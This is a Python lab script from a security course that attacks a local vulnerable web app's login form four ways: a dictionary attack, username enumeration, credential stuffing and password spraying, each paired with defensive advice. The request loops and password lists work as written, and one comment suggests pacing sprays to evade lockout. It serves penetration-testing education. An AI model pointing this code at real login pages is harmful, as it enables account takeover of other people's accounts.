#!/usr/bin/env python3
"""
============================================================================
MODULE 4, LAB 14: Brute Force Login Script
============================================================================

🎯 OBJECTIVE: Build a login brute force tool that demonstrates why
              account lockout policies and rate limiting matter.

💡 WHY THIS MATTERS:
   - Brute force is one of the simplest and most common attacks
   - Weak passwords + no lockout = guaranteed compromise
   - Understanding brute force helps you recommend proper defenses
   - This is tested in EVERY penetration test

📝 HOW TO RUN:
   1. Start the vulnerable app first
   2. python3 14_brute_force_login.py

============================================================================
"""

import requests
import sys
import time
import itertools
import string
from datetime import datetime

BASE_URL = "http://127.0.0.1:5000"


def main():
    print("""
╔══════════════════════════════════════════════════════╗
║       🔨 Login Brute Force Toolkit                   ║
║       Understanding credential attacks               ║
╚══════════════════════════════════════════════════════╝
    """)
    
    try:
        requests.get(f"{BASE_URL}/login", timeout=3)
    except requests.ConnectionError:
        print("[-] Cannot reach the vulnerable app! Start it first.")
        sys.exit(1)
    
    # Run all brute force demonstrations
    demo_1_dictionary_attack()
    demo_2_username_enumeration()
    demo_3_credential_stuffing()
    demo_4_password_spray()
    
    print("\n" + "=" * 60)
    print("  ✅ Brute Force Lab Complete!")
    print("=" * 60)


# ============================================================================
# DEMO 1: Dictionary Attack
# ============================================================================

def demo_1_dictionary_attack():
    """
    Dictionary attack: try passwords from a wordlist against one user.
    
    🔍 HOW IT WORKS:
       - We know (or guess) a valid username: 'admin'
       - We try every password from a list until one works
       - This is the simplest form of brute force
    
    🔍 DEFENSE: Account lockout after N failed attempts
    """
    
    print("=" * 60)
    print("  DEMO 1: Dictionary Attack")
    print("=" * 60)
    
    target_user = "admin"
    
    # Simulated wordlist (in real life, use rockyou.txt)
    # 🔍 PENTEST NOTE: Order matters! Put most common passwords first.
    wordlist = [
        "password", "123456", "admin", "letmein", "welcome",
        "monkey", "dragon", "master", "qwerty", "login",
        "passw0rd", "hello123", "admin123",  # <-- correct password!
        "root", "toor", "test", "guest",
    ]
    
    print(f"\n[*] Target:   {target_user}")
    print(f"[*] Wordlist: {len(wordlist)} passwords")
    print(f"[*] Starting dictionary attack...\n")
    
    session = requests.Session()
    start_time = time.time()
    
    for attempt, password in enumerate(wordlist, 1):
        # Send login request
        response = session.post(f"{BASE_URL}/login", data={
            "username": target_user,
            "password": password
        }, allow_redirects=False)
        
        # Check if login succeeded (302 redirect = success)
        if response.status_code == 302:
            elapsed = time.time() - start_time
            print(f"    [Attempt {attempt:3d}] {password:20s} ✅ SUCCESS!")
            print(f"\n    [+] 🔓 Password found: {password}")
            print(f"    [+] Attempts: {attempt}")
            print(f"    [+] Time: {elapsed:.2f}s")
            print(f"    [+] Speed: {attempt/elapsed:.1f} attempts/sec")
            return password
        else:
            print(f"    [Attempt {attempt:3d}] {password:20s} ❌ Failed")
        
        # Clear session cookies between attempts
        session.cookies.clear()
    
    print(f"\n    [-] Password not found in wordlist")
    return None


# ============================================================================
# DEMO 2: Username Enumeration
# ============================================================================

def demo_2_username_enumeration():
    """
    Username enumeration: determine which usernames exist.
    
    🔍 HOW IT WORKS:
       Some apps respond differently for valid vs invalid usernames:
       - Valid user + wrong password: "Invalid password"
       - Invalid user: "User not found"
       
       Even subtle differences (response time, content length) can leak info.
    
    🔍 DEFENSE: Use generic messages: "Invalid username or password"
                Ensure consistent response times.
    """
    
    print("\n" + "=" * 60)
    print("  DEMO 2: Username Enumeration")
    print("=" * 60)
    
    # Usernames to test
    test_usernames = [
        "admin", "administrator", "root", "user", "john", "jane",
        "bob", "alice", "charlie", "dave", "eve", "frank",
        "superadmin", "test", "guest", "oracle", "mysql",
        "backup", "service", "deploy", "www-data"
    ]
    
    print(f"\n[*] Testing {len(test_usernames)} usernames...")
    print(f"[*] Looking for differences in server responses...\n")
    
    session = requests.Session()
    results = {"valid": [], "invalid": []}
    
    for username in test_usernames:
        session.cookies.clear()
        
        response = session.post(f"{BASE_URL}/login", data={
            "username": username,
            "password": "definitely_wrong_password_xyz"
        }, allow_redirects=False)
        
        response_length = len(response.text)
        response_time = response.elapsed.total_seconds()
        
        # 🔍 ANALYSIS: Check multiple indicators
        # Different response lengths suggest different code paths
        # (valid user → "wrong password" vs invalid user → "user not found")
        
        # For our vulnerable app, both cases say "Invalid username or password"
        # but we can still analyze response length and timing
        
        if response.status_code == 302:
            # This shouldn't happen with a wrong password, but check anyway
            print(f"    {username:20s} | {response_length:5d} bytes | "
                  f"{response_time:.3f}s | ⚠️ LOGGED IN?!")
            results["valid"].append(username)
        else:
            # Store for analysis
            results.setdefault(response_length, []).append(
                (username, response_time)
            )
            print(f"    {username:20s} | {response_length:5d} bytes | "
                  f"{response_time:.3f}s")
    
    # Analyze results
    print(f"\n[*] Analysis:")
    print(f"    🔍 If valid and invalid usernames produce different response")
    print(f"       lengths or times, we can enumerate valid accounts.")
    print(f"    In a properly secured app, all responses should be identical.")
    print()


# ============================================================================
# DEMO 3: Credential Stuffing
# ============================================================================

def demo_3_credential_stuffing():
    """
    Credential stuffing: use leaked username:password pairs.
    
    🔍 HOW IT WORKS:
       When a data breach leaks credentials, attackers try those SAME
       credentials on OTHER services. Why? Because people REUSE passwords!
       
       If user "john" has password "password123" on a breached forum,
       there's a good chance that works on their email, bank, work login, etc.
    
    🔍 DEFENSE: Multi-factor authentication (MFA)
                Credential breach monitoring
                Password reuse prevention
    """
    
    print("=" * 60)
    print("  DEMO 3: Credential Stuffing Attack")
    print("=" * 60)
    
    # Simulated leaked credential pairs (from a "breach")
    leaked_creds = [
        ("admin",   "admin123"),      # Likely reused
        ("john",    "password123"),    # Common password reuse
        ("jane",    "letmein"),        # Simple password
        ("bob",     "qwerty"),         # Very common
        ("unknown", "unknownpass"),    # Invalid user
        ("alice",   "wrongpassword"),  # Valid user, wrong password
        ("charlie", "trustno1"),       # Ironic password
        ("hacker",  "hacked"),         # Invalid user
    ]
    
    print(f"\n[*] Simulated 'breach database' contains {len(leaked_creds)} credential pairs")
    print("[*] Testing each pair against the target application...\n")
    
    session = requests.Session()
    successes = []
    
    for username, password in leaked_creds:
        session.cookies.clear()
        
        response = session.post(f"{BASE_URL}/login", data={
            "username": username,
            "password": password
        }, allow_redirects=False)
        
        if response.status_code == 302:
            successes.append((username, password))
            print(f"    {username:15s}:{password:20s} → ✅ ACCESS GRANTED!")
        else:
            print(f"    {username:15s}:{password:20s} → ❌ Failed")
    
    print(f"\n    [+] 📊 Results: {len(successes)}/{len(leaked_creds)} "
          f"credentials worked ({len(successes)*100//len(leaked_creds)}%)")
    
    if successes:
        print(f"    [+] Compromised accounts:")
        for u, p in successes:
            print(f"        🔓 {u}:{p}")
    print()


# ============================================================================
# DEMO 4: Password Spray
# ============================================================================

def demo_4_password_spray():
    """
    Password spray: try ONE password against MANY usernames.
    
    🔍 HOW IT WORKS:
       Instead of many passwords against one user (which triggers lockout),
       try ONE common password against ALL users. Then try the next password.
       
       This avoids account lockout because each account only gets 1-2 attempts.
       
       Example:
         Round 1: Try "password123" against all 100 users
         Round 2: Try "admin123" against all 100 users
         Round 3: Try "Welcome1" against all 100 users
       
       Each user only sees 3 failed attempts — below most lockout thresholds!
    
    🔍 DEFENSE: Detect spray patterns (many users, same password)
                Use progressive delays
                Require MFA for all users
    """
    
    print("=" * 60)
    print("  DEMO 4: Password Spray Attack")
    print("=" * 60)
    
    # Known or guessed usernames (from enumeration phase)
    usernames = ["admin", "john", "jane", "bob", "alice", "charlie", 
                 "dave", "eve", "frank", "superadmin"]
    
    # Common passwords to spray (try these one at a time)
    # 🔍 PENTEST NOTE: Choose passwords based on the target's password policy.
    #    If policy requires 8+ chars with a number: try "Password1", "Welcome1"
    spray_passwords = [
        "password123",    # #1 most common enterprise password
        "admin123",       # Default admin password
        "letmein",        # Classic weak password
        "qwerty",         # Keyboard pattern
    ]
    
    print(f"\n[*] Usernames: {len(usernames)}")
    print(f"[*] Passwords to spray: {len(spray_passwords)}")
    print(f"[*] Total attempts: {len(usernames) * len(spray_passwords)}")
    print(f"\n[*] Starting password spray...\n")
    
    session = requests.Session()
    all_successes = []
    
    for round_num, password in enumerate(spray_passwords, 1):
        print(f"  --- Round {round_num}: Spraying '{password}' ---")
        
        round_successes = []
        for username in usernames:
            session.cookies.clear()
            
            response = session.post(f"{BASE_URL}/login", data={
                "username": username,
                "password": password
            }, allow_redirects=False)
            
            if response.status_code == 302:
                round_successes.append(username)
                print(f"    {username:15s} → ✅ SUCCESS!")
            else:
                print(f"    {username:15s} → ❌")
        
        all_successes.extend([(u, password) for u in round_successes])
        
        if round_successes:
            print(f"  [+] Round {round_num}: {len(round_successes)} accounts compromised!")
        else:
            print(f"  [-] Round {round_num}: No hits")
        
        # 🔍 PENTEST NOTE: In real attacks, add a delay between rounds
        # to avoid detection and lockout.
        # time.sleep(300)  # Wait 5 minutes between rounds
        print()
    
    # Summary
    print("=" * 40)
    print(f"  📊 Password Spray Summary:")
    print(f"  Total accounts tested: {len(usernames)}")
    print(f"  Total compromised:     {len(all_successes)}")
    print(f"  Success rate:          {len(all_successes)*100//(len(usernames) * len(spray_passwords))}%")
    
    if all_successes:
        print(f"\n  Compromised accounts:")
        for u, p in all_successes:
            print(f"    🔓 {u}:{p}")
    
    print()
    
    # Defensive recommendations
    print("  🛡️  Defensive Recommendations:")
    print("    1. Implement account lockout after 5 failed attempts")
    print("    2. Add progressive delays (1s, 2s, 4s, 8s...)")
    print("    3. Detect spray patterns (same password, many users)")
    print("    4. Require Multi-Factor Authentication (MFA)")
    print("    5. Monitor for credential stuffing with breach databases")
    print("    6. Enforce strong password policies")
    print()


if __name__ == "__main__":
    main()
